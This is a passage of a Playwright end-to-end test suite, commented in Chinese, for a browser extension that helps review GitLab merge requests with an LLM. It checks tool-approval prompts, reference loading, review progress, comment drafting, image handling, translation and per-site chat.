  await finished();
  check(mcpLog.length === 1 && mcpLog[0].name === 'get_issue', '查询类工具免确认执行');
  check(req('JIRA-R').body.messages.at(-1).content === '{"key":"ABC-1","summary":"需求-get_issue"}', '结果返回给 LLM');
  check(!req('JIRA-R').body.tools.some((t) => t.function.name.includes('update_issue')), '修改类工具默认不提供给 LLM');

  // 启用修改类工具，且不能设为免确认
  await panel.getByRole('button', { name: '设置' }).click();
  await panel.locator('.tools summary').click();
  const sel = panel.getByLabel('update_issue 的权限');
  check((await sel.locator('option').allTextContents()).join() === '关闭,每次确认', '修改类工具没有免确认选项');
  await sel.selectOption('confirm');
  // 图形界面添加 SKILL
  await panel.getByRole('button', { name: '添加 SKILL' }).click();
  await panel.getByLabel('名称').fill('幂等检查');
  await panel.getByLabel('指令', { exact: true }).fill('检查是否会重复提交');
  await panel.getByLabel('自动生效的文件').fill('**/module3/**');
  await panel.getByText('匹配当前 MR 中的 1 个文件').waitFor();
  await panel.locator('.card').getByRole('button', { name: '保存' }).click();
  await shot(panel, 'settings2');
  await panel.getByRole('button', { name: '返回' }).click();

  // 拒绝与允许
  await box.fill('JIRA-W 第一次'); await box.press('Enter');
  await panel.locator('.approve').waitFor();
  check(mcpLog.length === 1, '确认前不得执行');
  await shot(panel, 'approve');
  await panel.getByRole('button', { name: '拒绝' }).click();
  await finished();
  check(mcpLog.length === 1 && req('JIRA-W 第一次').body.messages.at(-1).content.includes('用户拒绝'), '拒绝后不执行');
  await box.fill('JIRA-W 第二次'); await box.press('Enter');
  await panel.getByRole('button', { name: '允许这一次' }).click();
  await finished();
  check(mcpLog.length === 2 && mcpLog[1].name === 'update_issue', '允许后执行一次');
  await box.fill('JIRA-W 第三次'); await box.press('Enter');
  await panel.locator('.approve').waitFor();
  await panel.getByRole('button', { name: '停止' }).click();
  await finished();
  check(mcpLog.length === 2 && !(await panel.locator('.approve').count()), '停止回答视为拒绝');

  // / 与 @ 菜单
  await box.pressSequentially('/幂');
  await panel.locator('.menu li[aria-selected=true]').waitFor();
  await box.press('Enter');
  await box.pressSequentially('@service7');
  await panel.locator('.menu li[aria-selected=true]').waitFor();
  await shot(panel, 'menu');
  await box.press('Enter');
  check((await panel.locator('.pick').allTextContents()).join('|') === '/幂等检查 ×|@Service7.ts ×', '显示已选 SKILL 和文件：' + (await panel.locator('.pick').allTextContents()).join('|'));
  await box.pressSequentially('SKILL 提问'); await box.press('Enter');
  await finished();
  const c1 = req('问题：SKILL 提问').body.messages.findLast((m) => m.role === 'user').content;
  check(c1.includes('检查是否会重复提交') && c1.includes('- src/module7/Service7.ts'), 'SKILL 与文件进入提问');
  check(!(await panel.locator('.pick').count()), '发送后清除已选项');
  // 整个 MR 的导读：自动带上匹配的 SKILL，不自动跳转
  await panel.getByRole('button', { name: '生成导读' }).click();
  await finished();
  check((await last.locator('.q').textContent()) === '整个 MR/幂等检查生成导读', '导读标题：' + (await last.locator('.q').textContent()));
  await shot(panel, 'phase2');
  check(!errors.length, `页面报错：${errors.join('；')}`);
}

/** 参考资料：推荐、添加、部分内容、粘贴、MCP 修复后重读、重开保留。 */
async function references(b) {
  const { panel, errors } = await b.open('305');
  await importCfg(panel, MOCK);
  const refs = panel.locator('.refs'), ask = async (q, n) => { await panel.getByLabel('问题').fill(q); await panel.getByLabel('问题').press('Enter'); await until(async () => (await panel.locator('.turn footer').count()) === n, `${q} 完成`); return llmLog.findLast((x) => x.raw.includes(`问题：${q}`)).body.messages; };
  await panel.getByRole('button', { name: '全部添加' }).waitFor();
  check((await panel.locator('.tips .line .ellipsis').allTextContents()).length === 2, '推荐单号与文档，且去重：' + (await panel.locator('.tips .line .ellipsis').allTextContents()).join('|'));
  await shot(panel, 'refs-tips');
  await panel.getByRole('button', { name: '全部添加' }).click();
  await until(async () => (await refs.locator('.tag').allTextContents()).join() === '全文,部分内容', '显示读取状态');
  check((await refs.locator('.ref .ellipsis').allTextContents()).join('|') === 'ABC-7 库存校验|下单设计', '显示真实标题');
  await shot(panel, 'refs');
  const m1 = await ask('REF 一', 1);
  check(m1[3].role === 'user' && m1[3].content.includes('工单描述内容') && m1[3].content.includes('摘要第一条') && m1[3].content.includes('只是部分内容'), '资料位于 diff 之后并标明不完整');
  // 粘贴全文
  await refs.locator('summary').click();
  await refs.getByRole('button', { name: '粘贴全文' }).click();
  await panel.getByLabel('资料内容').fill('手动粘贴的全文');
  await refs.locator('.card').getByRole('button', { name: '保存' }).click();
  await until(async () => (await refs.locator('.tag').allTextContents()).join() === '全文,全文', '粘贴后为全文');
  const m2 = await ask('REF 二', 2);
  check(m2[3].content.includes('手动粘贴的全文') && !m2[3].content.includes('摘要第一条'), '使用粘贴的全文');
  check(JSON.stringify(m1.slice(0, 3)) === JSON.stringify(m2.slice(0, 3)), '更换资料不影响 diff 前缀');
  // MCP 修复后重读
  pageFixed = true;
  await refs.getByRole('button', { name: '重读' }).nth(1).click();
  await until(async () => (await refs.locator('.tag').allTextContents()).join() === '全文,全文', '重读完成');
  const m3 = await ask('REF 三', 3);
  check(m3[3].content.includes('全文第二条：失败时拒绝下单'), 'MCP 修复后读到全文');
  // 无法识别的输入；重开后保留；移除
  await panel.getByLabel('添加参考资料').fill('随便写点');
  await refs.getByRole('button', { name: '添加', exact: true }).click();
  await panel.getByText('以上内容无法识别').waitFor();
  await panel.reload();
  await until(async () => (await refs.locator('.tag').allTextContents()).join() === '全文,全文', '重开后保留资料');
  check(!(await panel.locator('.tips').count()), '已添加的不再推荐');
  await panel.getByRole('button', { name: '需求对照' }).click();
  await until(async () => (await panel.locator('.turn footer').count()) === 4, '需求对照完成');
  await shot(panel, 'refs-chat');
  await refs.locator('summary').click();
  await panel.getByRole('button', { name: /^移除 ABC-7/ }).click();
  const m4 = await ask('REF 四', 5);
  check(!m4[3].content.includes('工单描述内容'), '移除后不再发送');
  const stored = await b.sw.evaluate(async () => JSON.stringify(await chrome.storage.local.get(null)));
  check(!stored.includes('失败时拒绝下单'), '自动读取的内容不写入磁盘');
  check(!errors.length, `页面报错：${errors.join('；')}`);
}

/** 真实 Jira 与 Confluence：用用户提供的文档验证识别、推荐和读取。 */
async function realRefs(b) {
  const { panel } = await b.open('306');
  await panel.locator('.composer, .settings').first().waitFor();
  if (await panel.locator('.settings').count()) await importCfg(panel, realConfig());
  await until(async () => (await panel.locator('.tips .line .ellipsis').allTextContents()).some((x) => x.includes(REAL.docTitle)), '按单号推荐到真实文档', 25_000);
  await panel.getByRole('button', { name: `添加 ${REAL.issueKey}`, exact: true }).first().click(); // 第一条是 Jira 单；可能另有同名页面
  await panel.getByLabel('添加参考资料').fill(REAL.docUrl);
  await panel.getByLabel('添加参考资料').press('Enter');
  await until(async () => { const t = await panel.locator('.refs .tag').allTextContents(); return t.length === 2 && !t.includes('正在读取'); }, '真实资料读取完成', 30_000);
  const tags = (await panel.locator('.refs .tag').allTextContents()).join();
  mark(`真实资料状态（Jira 单, Confluence 文档）：${tags}`);
  check(/^全文,(全文|部分内容)$/.test(tags), `真实资料应可读取：${tags}`);
}

/** 疑点标记、审阅进度、先人后 AI、发布评论，以及新提交后的处理。 */
async function review(b) {
  const { mr, panel, errors } = await b.open('307');
  await importCfg(panel, { ...MOCK, llms: [{ ...MOCK.llms[0], model: 'm3' }] });
  const tab = (n) => panel.getByRole('tab', { name: new RegExp(`^${n}`) }), tabText = async (n, want) => until(async () => (await tab(n).textContent()) === want, `标签应为「${want}」，实际「${await tab(n).textContent()}」`);
  const turns = (n) => until(async () => (await panel.locator('.turn footer').count()) === n, `第 ${n} 轮回答完成`);
  const pageBox = (i) => mr.locator(`[id="${sha(F(i))}"] [data-viewed-checkbox]`);
  await tabText('进度', '进度 1/35'); // 沿用页面上已有的 Viewed 勾选
  await pageBox(34).waitFor({ state: 'attached' });

  // 下一个未看
  await tab('进度').click();
  await panel.getByRole('button', { name: '下一个未看' }).click();
  await until(async () => inView(await rowTop(mr, 1, 6)), '跳到下一个未看的文件');
  // 勾选其他文件时页面保持原位；勾选正在看的文件后，不得退回上一个文件
  const row = (i) => panel.locator('.files li').filter({ hasText: `Service${i}.ts` }), settle = () => new Promise((r) => setTimeout(r, 700));
  const openAt = async (i) => { await row(i).locator('.link').click(); await until(async () => inView(await rowTop(mr, i, 6)) && (await row(i).getAttribute('aria-current')) === 'true', `打开 Service${i}`); await settle(); };
  await openAt(10);
  const stay = await rowTop(mr, 10, 6);
  for (const i of [25, 11, 2]) for (const on of [true, false]) {
    await row(i).locator('input').setChecked(on); await settle();
    const y = await rowTop(mr, 10, 6);
    check(y !== null && Math.abs(y - stay) <= 2, `${on ? '勾选' : '取消'} Service${i} 后页面应停在原位（原 ${stay}，现 ${y}）`);
  }
  for (const i of [10, 34]) {
    await openAt(i);
    await row(i).locator('input').check(); await settle();
    const cur = Number((await panel.locator('.files li[aria-current]').textContent()).match(/Service(\d+)/)[1]);
    check(cur === i || cur === i + 1, `看完 Service${i} 后当前文件应为它或下一个，实际 Service${cur}`);
    await row(i).locator('input').uncheck(); await settle();
  }
  // 先人后 AI
  await panel.getByRole('button', { name: '设置' }).click();
  await panel.getByLabel(/先人后 AI/).check();
  await panel.getByRole('button', { name: '返回' }).click();
  await tab('疑点').click();
  await panel.getByRole('button', { name: '检查整个 MR' }).click();
  await turns(1);
  check((await tab('疑点').textContent()) === '疑点', '看完文件前不显示疑点数');
  check(!(await panel.locator('.turn').textContent()).includes('机密推理'), '先人后 AI 时不显示思考过程');
  const req = (q) => llmLog.findLast((x) => x.body.model === 'm3' && x.raw.includes(q));
  check(req('检查整个 MR').raw.includes('先人后 AI') && req('检查整个 MR').body.messages.at(-1).content.includes('9999 不在本 MR 的 diff 中'), '告知模式，并退回不真实的位置');
  await tab('疑点').click();
  await panel.getByText('有 2 条 AI 疑点暂不显示').waitFor();
  check(!(await panel.locator('.finding').count()), '疑点内容不显示');
  // 双向同步 Viewed
  await tab('进度').click();
  check(!(await panel.locator('.files').textContent()).includes('条疑点'), '进度列表不泄露疑点位置');
  await panel.getByLabel(`已看完 ${F(30)}`).check();
  await until(() => pageBox(30).isChecked(), '面板勾选同步到页面');
  await tabText('疑点', '疑点 1');
  await pageBox(3).click();
  await tabText('进度', '进度 3/35'); await tabText('疑点', '疑点 2');
  await shot(panel, 'progress');
  // 判断疑点；误报告知 LLM
  await tab('疑点').click();
  await shot(panel, 'findings');
  const item = (n) => panel.locator('.finding').filter({ hasText: n });
  await item('疑点10').getByRole('button', { name: '误报' }).click();
  await tabText('疑点', '疑点 1');
  await tab('对话').click();
  await panel.getByLabel('问题').fill('再看看'); await panel.getByLabel('问题').press('Enter');
  await turns(2);
  check(req('问题：再看看').body.messages.findLast((m) => m.role === 'user').content.includes(`[用户判定为误报] ${F(3)}:10`), '误报告知 LLM');
  // 从疑点发评论：编辑、二次确认、转义
  await tab('疑点').click();
  await item('疑点13').getByRole('button', { name: '写评论' }).click();
  await panel.getByText('以 / 开头的行会自动转义').waitFor();
  await item('疑点13').getByRole('button', { name: '立即发布' }).click();
  await panel.getByRole('button', { name: '确认发布，所有人可见' }).waitFor();
  check(!writes.length, '二次确认前不得发送');
  await shot(panel, 'comment');
  await item('疑点13').getByRole('button', { name: '存为待提交评论' }).click();
  await item('疑点13').getByText('已存为待提交评论').waitFor();
  check(posts.length === 1 && posts[0].path === '/api/v4/projects/demo%2Forder-service/merge_requests/307/draft_notes', `草稿接口：${JSON.stringify(posts)}`);
  check(JSON.stringify(posts[0].body) === JSON.stringify({ note: '请确认幂等\n\\/merge', position: { position_type: 'text', base_sha: 'base', start_sha: 'start', head_sha: 'sha1', old_path: F(30), new_path: F(30), new_line: 13 } }), `草稿内容：${JSON.stringify(posts[0].body)}`);
  check((await item('疑点13').getByRole('button', { name: '确认', exact: true }).getAttribute('aria-pressed')) === 'true', '发评论后视为确认');
  // 从回答发评论：失败、结果不明、成功
  await tab('对话').click();
  const last = panel.locator('.turn').last(), box = panel.getByLabel('评论内容');
  await last.getByRole('button', { name: '写评论' }).click();
  await until(async () => (await box.inputValue()) === '这里缺少幂等校验，重试会重复提交。建议加唯一单号。', '生成简短评论，而不是回答里的代码块：' + (await box.inputValue()));
  const ask = llmLog.findLast((x) => x.raw.includes('改写成发给作者')).body;
  check(!ask.tools && ask.messages.length === 2 && ask.messages[1].content.includes(`${F(30)}:13 这一行`), '生成评论时只发回答和所在行');
  await shot(panel, 'draft');
  await box.fill('FAIL'); await last.getByRole('button', { name: '存为待提交评论' }).click();
  await last.getByText('HTTP 400').waitFor();
  await box.fill('DROP'); await last.getByRole('button', { name: '存为待提交评论' }).click();
  await last.getByText('评论可能已经发出').waitFor();
  await box.fill('整体意见'); await last.getByLabel(/评论在/).uncheck();
  await last.getByRole('button', { name: '立即发布' }).click();
  await last.getByRole('button', { name: '确认发布，所有人可见' }).click();
  await box.waitFor({ state: 'detached' });
  check(posts.length === 2 && posts[1].path.endsWith('/307/discussions') && JSON.stringify(posts[1].body) === '{"body":"整体意见"}', `发布内容：${JSON.stringify(posts[1])}`);
  // 新提交：改动过的文件需重看，疑点按内容重新定位
  reviewV2 = true;
  await panel.reload();
  await tabText('进度', '进度 2/35');
  await tab('进度').click();
  await panel.locator('.files li').filter({ hasText: 'Service30.ts' }).getByText('有更新').waitFor();
  await tab('疑点').click();
  await item('疑点13').getByText('基于旧版本提出').waitFor();
  check((await item('疑点13').locator('.cite').first().textContent()) === 'Service30.ts:14', '按内容重新定位：' + (await item('疑点13').locator('.cite').first().textContent()));
  await panel.getByRole('button', { name: '设置' }).click();
  await panel.getByText('确认 1，误报 1').waitFor();
  // 清除疑点：取消则保留；确认后清空，进度不变，重开仍为空
  await panel.getByRole('button', { name: '返回' }).click();
  const progress = await tab('进度').textContent();
  await tab('疑点').click();
  const count = await panel.locator('.finding').count();
  let asked = '';
  panel.once('dialog', (d) => { asked = d.message(); void d.dismiss(); });
  await panel.getByRole('button', { name: '清除疑点' }).click();
  check(count > 0 && (await panel.locator('.finding').count()) === count, '取消后疑点保留');
  check(asked.includes('全部 2 条疑点') && asked.includes('2 条你的判断和 1 条评论记录'), `确认提示：${asked}`);
  panel.once('dialog', (d) => void d.accept());
  await panel.getByRole('button', { name: '清除疑点' }).click();
  await panel.getByRole('button', { name: '检查整个 MR' }).waitFor();
  await tabText('疑点', '疑点');
  check((await tab('进度').textContent()) === progress, '审阅进度不受影响');
  await panel.reload();
  await tab('疑点').click();
  await panel.getByRole('button', { name: '检查整个 MR' }).waitFor();
  check(!(await panel.locator('.finding').count()), '重开后仍为空');
  check(!errors.length, `页面报错：${errors.join('；')}`);
}

/** 折叠、问题样式、图片粘贴与查看、翻译。 */
async function extras(b) {
  const { panel, errors } = await b.open('309');
  await importCfg(panel, { ...MOCK, llms: [{ ...MOCK.llms[0], model: 'm4', multimodal: true }, { id: 'text', name: '纯文本', baseUrl: MOCK.llms[0].baseUrl, model: 'm5', apiKey: 'k' }], mcpServers: [] });
  const box = panel.getByLabel('问题'), turns = (n) => until(async () => (await panel.locator('.turn footer').count()) === n, `第 ${n} 轮回答完成`);
  const req = (model) => llmLog.findLast((x) => x.body.model === model && x.body.max_tokens !== 1).body;
  const height = async () => (await panel.locator('.turns').boundingBox()).height;
  const paste = (colors, text) => panel.evaluate(async ([colors, text]) => {
    const dt = new DataTransfer();
    for (const color of colors) {
      const c = Object.assign(document.createElement('canvas'), { width: 2400, height: 800 }), g = c.getContext('2d');
      g.fillStyle = color; g.fillRect(0, 0, 2400, 800);
      dt.items.add(new File([await new Promise((r) => c.toBlob(r, 'image/png'))], `${color}.png`, { type: 'image/png' }));
    }
    if (text) dt.setData('text/plain', text);
    document.querySelector('textarea[aria-label="问题"]').dispatchEvent(new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true }));
  }, [colors, text]);

  // 上下折叠：回答区域变大，状态重开后保留
  await panel.locator('.status').waitFor();
  const h0 = await height();
  await panel.getByRole('button', { name: '▴ 收起' }).click();
  check(!(await panel.locator('.status, .refs').count()) && (await height()) > h0, '收起上方');
  const h1 = await height();
  await panel.getByRole('button', { name: '▾ 收起' }).click();
  check(!(await panel.locator('.quick').count()) && (await height()) > h1, '收起下方');
  check(await panel.getByRole('button', { name: '发送' }).isVisible(), '收起后仍可发送');
  await panel.reload();
  await panel.locator('.composer').waitFor();
  check(!(await panel.locator('.status, .quick').count()), '折叠状态保留');
  await panel.getByRole('button', { name: '▾ 展开' }).click();
  await panel.getByRole('button', { name: '▴ 展开' }).click();
  await panel.locator('.quick').waitFor();

  // 粘贴图片：缩小、移除、查看
  await paste(['#ff0000', '#00ff00']);
  await until(async () => (await panel.locator('.composer .thumb').count()) === 2, '显示两张缩略图');
  await paste(['#0000ff'], '表格文字');
  await new Promise((r) => setTimeout(r, 300));
  check((await panel.locator('.composer .thumb').count()) === 2, '带文字的粘贴不当作图片');
  await panel.getByRole('button', { name: '移除图片 2' }).click();
  await panel.getByRole('button', { name: '查看图片 1' }).click();
  const viewer = panel.getByRole('dialog');
  // 图片必须真的可见：有足够尺寸，且位于图片中心的最上层元素就是它
  const seen = await viewer.locator('img').evaluate((e) => { const r = e.getBoundingClientRect(), v = e.closest('.stage').getBoundingClientRect(); return { w: Math.round(r.width), h: Math.round(r.height), stage: Math.round(v.height), top: document.elementFromPoint(r.x + r.width / 2, r.y + r.height / 2) === e }; });
  check(seen.w > 200 && seen.h > 50 && seen.stage > 500 && seen.top, `弹窗中看不到图片：${JSON.stringify(seen)}`);
  await shot(panel, 'viewer');
  await viewer.getByRole('button', { name: '放大' }).click();
  check((await viewer.getByTitle('恢复适应窗口').textContent()) === '125%', '按钮放大');
  await panel.keyboard.press('-'); await panel.keyboard.press('-');
  check((await viewer.getByTitle('恢复适应窗口').textContent()) === '80%', '键盘缩小');
  await panel.keyboard.press('Escape');
  await until(async () => !(await viewer.count()), 'Esc 关闭');
  await box.fill('图片颜色'); await box.press('Enter');
  await turns(1);
  const sent = req('m4').messages.findLast((m) => m.role === 'user').content;
  check(Array.isArray(sent) && sent.length === 2 && sent[0].text.includes('问题：图片颜色') && sent[1].image_url.url.startsWith('data:image/png;base64,'), '图片随问题发给模型');
  const size = await panel.evaluate((u) => new Promise((r) => { const i = new Image(); i.onload = () => r([i.width, i.height]); i.src = u; }), sent[1].image_url.url);
  check(size.join('x') === '1568x523', `大图应缩小：${size.join('x')}`);
  check(!(await panel.locator('.composer .thumb').count()), '发送后清除');
  // 问题与回答中的图片都能查看；问题有蓝色背景
  check((await panel.locator('.q').evaluate((e) => getComputedStyle(e).backgroundColor)) === 'rgb(16, 104, 191)', '问题背景为蓝色');
  check((await panel.locator('.turn .thumb').count()) === 2, '问题和回答中各有一张图');
  await panel.locator('.turn .md').getByRole('button', { name: '查看图片 1' }).click();
  await viewer.getByRole('button', { name: '关闭 Esc' }).click();
  // 追问时历史中仍带图片
  await box.fill('再看一下'); await box.press('Enter');
  await turns(2);
  check(req('m4').messages.filter((m) => Array.isArray(m.content)).length === 1, '历史中保留图片');
  await shot(panel, 'images');
  // 切到不支持图片的模型：忽略图片，历史里也不带
  await panel.getByLabel('当前 LLM').selectOption('text');
  await paste(['#ff0000']);
  await panel.getByText('当前模型未勾选「支持图片」').waitFor();
  await box.fill('换个模型'); await box.press('Enter');
  await turns(3);
  check(req('m5').messages.every((m) => typeof m.content === 'string' || m.content === null), '不支持图片的模型只收到文字');
  check((await panel.locator('.turn').last().textContent()).includes('已忽略 1 张图片'), '提示已忽略');

  // 翻译：自动方向、独立于对话、可换模型、可停止
  await panel.getByRole('tab', { name: '翻译' }).click();
  const src = panel.getByLabel('原文'), out = panel.getByRole('region', { name: '译文' });
  await src.fill('幂等'); await src.press('Control+Enter');
  await out.getByText('第二行').waitFor();
  let t = req('m5');
  check(t.messages.length === 2 && t.messages[1].content === '幂等' && t.messages[0].content.includes('目标语言：English') && !t.tools, '中文译成英文，且不带 MR 内容');
  check((await out.locator('img').count()) === 0, '译文中的远程图片不加载');
  await panel.getByLabel('翻译模型').selectOption('mock');
  await src.fill('idempotent'); await panel.getByRole('button', { name: '翻译', exact: true }).click();
  await out.getByText('idempotent').waitFor();
  t = req('m4');
  check(t.messages[0].content.includes('目标语言：简体中文'), '英文译成中文，使用所选模型');
  check((await panel.getByLabel('当前 LLM').inputValue()) === 'text', '翻译选模型不影响对话');
  await shot(panel, 'translate');
  await src.fill('WAIT'); await src.press('Control+Enter');
  await out.getByText('部分').waitFor();
  await panel.getByRole('button', { name: '停止' }).click();
  await panel.getByRole('button', { name: '翻译', exact: true }).waitFor();
  // 历史：停止的不记录；重开后原文、译文与历史仍在；点击取回并排到最前
  const history = panel.getByRole('list', { name: '翻译历史' }).getByRole('button');
  const sources = () => history.locator('span:first-child').allTextContents();
  check((await sources()).join() === 'idempotent,幂等', `历史顺序：${await sources()}`);
  await history.nth(1).click();
  check((await src.inputValue()) === '幂等' && (await out.textContent()).includes('第二行'), '从历史取回原文与译文');
  check((await sources()).join() === '幂等,idempotent', '点击的记录排到最前');
  const shown = await out.textContent();
  await panel.reload();
  await panel.getByRole('tab', { name: '翻译' }).click();
  check((await src.inputValue()) === '幂等' && (await out.textContent()) === shown, '重开后原文与译文仍在');
  check((await sources()).join() === '幂等,idempotent', '重开后历史仍在');
  // 只保留最近 20 条
  await b.sw.evaluate(() => chrome.storage.local.set({ translations: Array.from({ length: 20 }, (_, i) => ({ source: `旧${i}`, output: 'x', target: 'auto' })) }));
  await history.filter({ hasText: '旧19' }).waitFor();
  await src.fill('newest'); await src.press('Control+Enter');
  await history.filter({ hasText: 'newest' }).waitFor();
  check((await history.count()) === 20 && !(await history.filter({ hasText: '旧19' }).count()), '超出 20 条丢弃最旧的');
  await shot(panel, 'history');
  await panel.getByRole('tab', { name: '对话' }).click();
  check((await panel.locator('.turn').count()) === 3, '翻译不进入对话');
  // 翻译提示词：设置中修改后写入配置，可恢复默认
  await panel.getByRole('button', { name: '设置' }).click();
  const prompt = panel.getByLabel(/翻译提示词/);
  await prompt.fill('专业翻译 自定义 {{target}}');
  await panel.getByRole('button', { name: '保存翻译提示词' }).click();
  const stored = () => b.sw.evaluate(async () => JSON.parse((await chrome.storage.local.get('config')).config).prompts.translate);
  await until(async () => (await stored()) === '专业翻译 自定义 {{target}}', '提示词写入配置');
  await panel.getByRole('button', { name: '恢复默认' }).click();
  await until(async () => (await stored()).includes('只有一个单词'), '恢复默认');
  check(!errors.length, `页面报错：${errors.join('；')}`);
}

/** 非 MR 页面：通用对话按域名划分，可带上本页内容。 */
async function webChat(b) {
  const DOCS = 'https://docs.example.com';
  const { mr, panel, errors } = await b.open('', `${DOCS}/a`);
  await importCfg(panel, { ...MOCK, llms: [{ ...MOCK.llms[0], model: 'mw' }] });
  await panel.getByText('通用对话 docs.example.com').waitFor();
  check((await panel.getByRole('tab').allTextContents()).join() === '对话,翻译', '通用对话只有对话和翻译');
  const box = panel.getByLabel('问题'), turns = (n) => until(async () => (await panel.locator('.turn footer').count()) === n, `第 ${n} 轮回答完成`);
  const req = () => llmLog.findLast((x) => x.body.model === 'mw' && x.body.max_tokens !== 1).body;
  const users = () => req().messages.filter((m) => m.role === 'user').map((m) => m.content);
  const ask = async (q, n) => { await box.fill(q); await box.press('Enter'); await turns(n); };
  const toggle = panel.getByLabel('带上本页');

  // 默认不读页面
  check(!(await toggle.isChecked()), '默认关闭');
  await ask('在吗', 1);
  check(users()[0] === '问题：在吗' && !req().messages.some((m) => String(m.content).includes('周四冻结')), '关闭时不发送页面内容');
  check(req().messages[0].content.includes('研发团队的助手') && req().tools.every((t) => t.function.name.startsWith('mcp')), '使用通用提示词，只有 MCP 工具');
  check((await panel.getByRole('button', { name: '写评论' }).count()) === 0, '没有写评论');

  // 带上本页和选中文字
  await toggle.click();
  await until(async () => toggle.isChecked(), '打开开关');
  await mr.locator('#pick').selectText();
  await panel.getByRole('button', { name: '总结本页' }).click();
  await turns(2);
  const sent = users().at(-1);
  check(sent.includes('发布流程 /a') && sent.includes('用户选中了以下文字：\n周四冻结代码') && sent.includes('问题：总结这个页面'), `应带上页面和选中内容：${sent}`);
  check(!/页面密码|输入框内容|隐藏内容/.test(JSON.stringify(req())), '不读取密码、输入框和隐藏内容');
  check((await panel.locator('.q').last().textContent()).includes('选中文字 · docs 页面 /a'), '问题标明所用页面');
  await shot(panel, 'web-page');

  // 同一域名的另一页面仍是同一对话；内容相同只附一次
  await mr.goto(`${DOCS}/b`);
  await panel.locator('.composer .where', { hasText: 'docs 页面 /b' }).waitFor();
  check((await panel.locator('.turn').count()) === 2, '同一域名共用对话');
  await ask('这页讲什么', 3);
  await ask('再说一遍', 4);
  const all = users().join('\n');
  check(all.split('<page url=').length === 3 && users().at(-1).includes('见上文') && !users().at(-1).includes('<page url='), `每份页面内容只附一次：${users().at(-1)}`);
  await ask('查一下 JIRA', 5);
  check((await panel.locator('.turn').last().textContent()).includes('查找过程'), '通用对话可调用 MCP');

  // 另一个域名是另一段对话，开关按网站记住
  await mr.goto('https://wiki.example.com/x');
  await panel.getByText('通用对话 wiki.example.com').waitFor();
  check((await panel.locator('.turn').count()) === 0 && !(await toggle.isChecked()), '换域名后是新对话且开关关闭');
  await mr.goto(`${DOCS}/a`);
  await turns(5);
  check(await toggle.isChecked(), '回到原网站后开关仍打开');
  await panel.reload();
  await turns(5);
  check(await toggle.isChecked(), '重开侧边栏后对话和开关仍在');

  // MR 页面切换到代码审阅，GitLab 其他页面是通用对话
  await mr.goto(URLS(310));
  await panel.getByRole('tab', { name: '疑点' }).waitFor();
  check((await panel.locator('.turn').count()) === 0 && !(await toggle.count()), 'MR 页面用自己的对话');
  await mr.goto('https://gitlab.example.com/demo/order-service/-/issues');
  await panel.getByText('通用对话 gitlab.example.com').waitFor();
  await mr.goto(`${DOCS}/a`);
  await turns(5);
  await panel.getByRole('button', { name: '清空' }).click();
  await turns(0);
  await shot(panel, 'web-empty');
  // 输入框高度：在翻译页时切换网站（输入框隐藏中创建），以及侧边栏很窄时打开，都不能算错
  const tall = async () => (await box.boundingBox()).height;
  const normal = await tall();
  await panel.getByRole('tab', { name: '翻译' }).click();
  await mr.goto('https://wiki.example.com/x');
  await panel.getByText('通用对话 wiki.example.com').waitFor();
  await panel.getByRole('tab', { name: '对话' }).click();
  const hiddenMounted = await tall();
  await panel.setViewportSize({ width: 40, height: 800 });
  await panel.reload();
  await box.waitFor({ state: 'attached' });
  await panel.setViewportSize({ width: 420, height: 800 });
  await new Promise((r) => setTimeout(r, 200));
  const narrowMounted = await tall();
  check(Math.abs(hiddenMounted - normal) <= 2 && Math.abs(narrowMounted - normal) <= 2, `输入框高度应为 ${normal}：隐藏时创建 ${hiddenMounted}，窄宽度打开 ${narrowMounted}`);
  await box.fill('一\n二\n三\n四\n五');
  check((await tall()) > normal + 30, '多行时增高');
  await box.fill('行\n'.repeat(30));
  check((await tall()) === 180, `最高 180：${await tall()}`);
  await box.fill('');
  check(Math.abs((await tall()) - normal) <= 2, '清空后恢复');
  await mr.goto(`${DOCS}/a`);
  await panel.getByText('通用对话 docs.example.com').waitFor();
  // 通用会话补充要求：设置中保存后附加在内置提示词之后
  await panel.getByRole('button', { name: '设置' }).click();
  await panel.getByLabel(/通用会话补充要求/).fill('回答不超过一句');
  await panel.getByRole('button', { name: '保存', exact: true }).click();
  await panel.getByText('提示词已保存').waitFor();
  await panel.getByRole('button', { name: '返回' }).click();
  await ask('补充要求生效吗', 1);
  const system = req().messages[0].content;
  check(system.includes('研发团队的助手') && system.endsWith('补充要求：\n回答不超过一句'), `补充要求应附在内置提示词之后：${system}`);
  // 查找轮数：默认 50，可修改；到上限后要求直接作答并提示
  await panel.getByRole('button', { name: '设置' }).click();
  const rounds = panel.getByLabel(/单次提问最多查找轮数/);
  check((await rounds.inputValue()) === '50', '默认 50 轮');
  await rounds.fill('1'); await rounds.blur();
  await panel.getByRole('button', { name: '返回' }).click();
  await ask('再查一下 JIRA', 2);
  const last = req();
  check(last.tool_choice === 'none' && last.messages.at(-1).content.includes('查找次数已用完'), '到上限后要求直接作答');
  check((await panel.locator('.turn').last().textContent()).includes('查找次数已到上限'), '回答上注明到达上限');
  // 「答题」按钮：出现在快捷栏，点击后无需在输入框写问题，始终带上页面内容
  check((await panel.locator('.bar .quick').getByRole('button', { name: '答题' }).count()) === 1, '勾选带上本页后显示答题按钮');
  const trBtn = (name) => panel.locator('.page-tr').getByRole('button', { name, exact: true });
  check((await trBtn('译英').count()) === 1 && (await trBtn('译中').count()) === 1 && (await trBtn('还原').count()) === 1, '勾选带上本页后显示译英、译中、还原三个按钮');
  check(await trBtn('还原').isDisabled(), '未翻译时还原不可用');
  await panel.getByRole('button', { name: '答题' }).click();
  await turns(3);
  const ans = users().at(-1);
  check(ans.includes('问题：') && ans.includes('题库或考试页面') && (ans.includes('发布流程 /a') || ans.includes('见上文')), `答题应带上页面内容：${ans.slice(0, 160)}`);
  check((await panel.locator('.turn').last().locator('.q').textContent()).includes('答题'), '问题标题标为答题');

  // 网页翻译：原地替换左侧页面文字
  await mr.goto(`${DOCS}/tr`);
  await panel.locator('.composer .where', { hasText: '/tr' }).waitFor();
  check(await trBtn('还原').isDisabled(), '新页面未翻译，还原不可用');
  await trBtn('译英').click();
  await until(async () => (await mr.locator('h1').textContent()) === '译:发布流程 /tr', '网页文字被替换为译文');
  check((await mr.locator('#pick').textContent()) === '译:周四冻结代码' && (await mr.locator('.q').textContent()) === '译:1. 3+5 等于几？', '段落逐段翻译');
  check((await mr.locator('code').textContent()) === 'const a = 1;' && (await mr.locator('[translate=no]').textContent()) === '品牌名不译', '代码块和不翻译元素保持原样');
  check((await mr.locator('input[type=password]').getAttribute('value')) === '页面密码' && (await mr.title()) === 'docs 页面 /tr', '不碰输入框与标题');
